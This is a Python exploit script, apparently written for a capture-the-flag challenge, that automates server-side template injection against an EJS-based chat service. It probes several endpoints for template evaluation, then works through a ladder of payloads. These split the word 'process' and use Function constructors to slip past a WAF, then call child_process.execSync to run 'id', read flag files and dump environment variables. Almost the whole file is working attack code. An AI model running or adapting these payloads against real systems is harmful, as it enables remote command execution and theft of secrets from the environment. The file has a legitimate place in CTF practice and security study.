#!/usr/bin/env python3
"""05 对话框：EJS SSTI 梯次打点（绕过 process/require 的 WAF）。

用法：
    python3 tools/t5_ejs.py --base http://10.0.0.6:8080 --dry-run
    python3 tools/t5_ejs.py --base http://10.0.0.6:8080
"""

from __future__ import annotations

import argparse
import json
import os
import re
import urllib.error
import urllib.parse
import urllib.request

FLAG_RE = re.compile(r"[A-Za-z0-9_]{1,24}\{[^}\s]{4,200}\}")

LADDER = [
    ("probe", "<%= 7*7 %>"),
    ("base", "<%= typeof base %>"),
    ("class", "<%= typeof class %>"),
    ("func", "<%= base.constructor.constructor('return 1')() %>"),
    ("global", "<%= base.constructor.constructor('return global')().process.version %>"),
    ("proc_split", "<%= globalThis['pro'+'cess'].version %>"),
    ("ffi", "<%= Function('return process')().version %>"),
    ("exec", "<%= base.constructor.constructor('return global')().process.mainModule"
             ".require('child_process').execSync('id;cat /flag* /app/flag 2>/dev/null;"
             "env | grep -i flag').toString() %>"),
    ("exec_split", "<%= globalThis['pro'+'cess'].mainModule.require('child_process')"
                   ".execSync('cat /flag* /app/flag 2>/dev/null;env').toString() %>"),
]

ENDPOINTS = [("POST", "/api/chat", "message"), ("POST", "/api/message", "message"),
             ("POST", "/chat", "message"), ("POST", "/api/v1/chat", "message"),
             ("GET", "/?q=", "q"), ("GET", "/chat?message=", "message")]


def send(base: str, method: str, path: str, payload: str | None, dry: bool = False) -> tuple[int, str]:
    url = base.rstrip("/") + path
    if dry:
        print(f"[dry] {method} {url} payload={payload!r}")
        return 0, ""
    data = None
    if method == "POST":
        data = json.dumps({"message": payload, "q": payload}, ensure_ascii=False).encode()
    req = urllib.request.Request(url, data=data, method=method,
                                 headers={"Content-Type": "application/json",
                                          "User-Agent": "arena/1.0"})
    try:
        with urllib.request.urlopen(req, timeout=8) as resp:  # noqa: S310
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read().decode("utf-8", "replace")
    except Exception as exc:  # noqa: BLE001
        return -1, f"{type(exc).__name__}: {exc}"


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", default=os.environ.get("TARGET_ENDPOINT", "").strip())
    ap.add_argument("--dry-run", action="store_true")
    args = ap.parse_args()
    base = (args.base or "").strip()
    if not base:
        print(json.dumps({"error": "no --base"}))
        return 2
    out: dict[str, object] = {"base": base}
    flags: list[str] = []
    working: list[str] = []

    # 1. 找能反射的入口
    entry = None
    for method, path, _param in ENDPOINTS:
        if method == "GET":
            status, body = send(base, "GET", path + urllib.parse.quote("<%= 1+1 %>"), None,
                                dry=args.dry_run)
        else:
            status, body = send(base, method, path, "<%= 1+1 %>", dry=args.dry_run)
        if args.dry_run:
            continue
        ok = "2" in body and "<%=" not in body
        print(json.dumps({"probe": path, "status": status, "eval": ok, "head": body[:120]},
                         ensure_ascii=False))
        if ok:
            entry = (method, path)
            break
    out["entry"] = entry
    if args.dry_run or entry is None:
        print(json.dumps(out, ensure_ascii=False, indent=2))
        return 0

    method, path = entry
    # 2. 循梯次升级
    for name, payload in LADDER:
        if method == "GET":
            status, body = send(base, "GET", path + urllib.parse.quote(payload), None)
        else:
            status, body = send(base, method, path, payload)
        found = FLAG_RE.findall(body)
        flags.extend(found)
        working.append(name)
        print(json.dumps({"step": name, "status": status, "flags": found, "head": body[:200]},
                         ensure_ascii=False))
        if found:
            break
    out["steps"] = working
    if flags:
        out["flags"] = sorted(set(flags))
    print(json.dumps(out, ensure_ascii=False, indent=2))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
